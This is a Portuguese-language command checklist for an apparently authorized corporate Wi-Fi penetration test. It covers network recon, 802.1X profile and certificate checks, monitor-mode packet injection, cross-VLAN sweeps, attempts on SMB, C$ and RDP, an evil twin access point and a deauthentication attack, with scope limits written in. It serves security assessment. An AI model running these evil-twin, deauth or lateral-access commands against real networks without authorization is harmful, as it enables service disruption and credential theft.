======================================================================
PENTESTE Wi-Fi ADAPTADO - COMANDOS
======================================================================
Placeholders: <IP_CORP> ativo corp | <FAIXA_CORP> ex. 10.0.20 | <BSSID>
<SSID_CORP> | <canal> | <freq> | <MAC_SEU_CLIENTE_TESTE> | <dominio_interno>
Explicacoes de cada comando: wifi-adaptado-explicacoes.txt
 
======================================================================
SETUP
======================================================================
 
Criar pastas de evidencias (Kali)
mkdir -p ~/work/pentest-wifi-corp/{evidencias,screens,relatorio}
 
Criar pasta de saida (Windows, cmd)
mkdir %USERPROFILE%\pentest-wifi-out
 
Instalar o ferramental (Kali)
sudo apt install -y aircrack-ng bettercap fluxion hcxdumptool hcxtools
 
======================================================================
TESTES
======================================================================
 
TESTE 1 - Baseline / recon da rede (Windows)
Objetivo: Registrar o estado inicial da rede (SSID, canal, auth, IP, gateway, DNS, VLAN,
          rotas, vizinhos) para servir de foto de referencia e comparar com os demais testes.
----------------------------------------
netsh wlan show interfaces
netsh wlan show networks mode=bssid > %USERPROFILE%\pentest-wifi-out\rede.txt
ipconfig /all                       > %USERPROFILE%\pentest-wifi-out\ipconfig.txt
route print
arp -a
nslookup <dominio_interno>


Procurar: SSID/canal/auth atual; IP, gateway, DNS e VLAN; rotas para redes que nao deveria
          alcancar; se resolve nomes internos a partir do segmento atual.
 
 
TESTE 2 - Perfil Wi-Fi corporativo, EAP e certificado (Windows)
Objetivo: Analisar o perfil 802.1X salvo: tipo de EAP, se o cliente valida o servidor RADIUS
          e se o certificado do usuario e exportavel.
----------------------------------------
netsh wlan show profiles
netsh wlan show profile name="<SSID>" xml > %USERPROFILE%\pentest-wifi-out\perfil.xml
findstr /i "EAPType Trusted Validate RemoteRadius" %USERPROFILE%\pentest-wifi-out\perfil.xml
certutil -verifystore -user MY
certmgr.msc -> cert Wi-Fi -> Detalhes -> "Exportable?"


Procurar: Validate DESLIGADO = aceita qualquer RADIUS (evil twin viavel).
          Chave EXPORTAVEL = cert pode ser copiado e reusado em outro device.
 
 
TESTE 3 - Modo monitor, prova de injecao e recon do alvo (Kali)
Objetivo: Colocar a placa em modo monitor na frequencia do alvo, provar que injeta pacotes
          e gravar o trafego do AP corporativo (base para os testes de PMF e Wi-Fi 6).
----------------------------------------
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo iw dev wlan0mon set freq <freq> 20
sudo aireplay-ng -9 wlan0mon        (prova de injecao)
sudo airodump-ng -c <canal> --bssid <BSSID> -w ~/work/pentest-wifi-corp/evidencias/recon wlan0mon


Procurar: injecao OK (senao metade dos testes ativos nao roda); clientes conectados e o
          handshake no arquivo recon-01.cap.

 
 
TESTE 4 - Confirmar em qual segmento cada autenticacao cai
Objetivo: Depois de autenticar no corporativo e no pessoal, estou no VLAN certo?
----------------------------------------
netsh wlan show interfaces
ipconfig /all

Procurar: Estou no VLAN certo?
 
 
TESTE 5 - Sweep da faixa corp a partir da VLAN pessoal (Windows)
Objetivo: Com a VLAN pessoal posso identificar IPs corporativos?
----------------------------------------
for /L %i in (1,1,254) do @ping -n 1 -w 200 <FAIXA_CORP>.%i | find "TTL" >> %USERPROFILE%\pentest-wifi-out\sweep.txt
 
 
TESTE 6 - Sweep da faixa corp a partir da VLAN pessoal (Linux)
Objetivo: Com a VLAN pessoal posso identificar IPs corporativos?
----------------------------------------
nmap -sn <FAIXA_CORP>.0/24
 
 
TESTE 7.1 - Tentar share SMB publico
Objetivo: Da VLAN pessoal, consigo montar um compartilhamento SMB (porta 445) de um ativo corp?
----------------------------------------
net use \\<IP_CORP>\public
 
 
TESTE 7.2 - Tentar admin share C$
Objetivo: Consigo acessar o share administrativo C$ do ativo corp a partir do segmento pessoal?
dir \\<IP_CORP>\C$
 
 
TESTE 8 - Tentar RDP no ativo corp
Objetivo: A porta 3389 (RDP) do ativo corp responde a partir da VLAN pessoal?
          Abriu tela de login = RDP alcancavel entre segmentos.
----------------------------------------
mstsc /v:<IP_CORP>
 
 
TESTE 9 - Testar portas
Objetivo: Testar da maquina pessoal de forma objetiva se as portas de servico (445 SMB, 3389 RDP) estao
          alcancaveis. Conectou = porta aberta/alcancavel; timeout = bloqueada (segmentacao OK).
----------------------------------------
curl -v --connect-timeout 5 telnet://<IP_CORP>:445
curl -v --connect-timeout 5 telnet://<IP_CORP>:3389
 
 
TESTE 10 - Evil twin no SSID corp (caso o certificado do user seja exportavel)
Objetivo: Se o cert e exportavel e o cliente nao valida o servidor, subir um AP gemeo com o
          mesmo SSID e medir quem roama e em quanto tempo o WIPS alerta. NAO crackear credencial.
          SO com autorizacao escrita e janela combinada com o PO/Yuri.
sudo airbase-ng -p -P -C -e "<SSID_CORP>" -c <canal> wlan0mon
 
 

TESTE 11 - Deauth SO contra o SEU cliente de teste
Objetivo: Comprovar se o AP aceita deauth (desassociacao) contra UM cliente de teste proprio.

sudo aireplay-ng -0 5 -a <BSSID> -c <MAC_SEU_CLIENTE_TESTE> wlan0mon
 
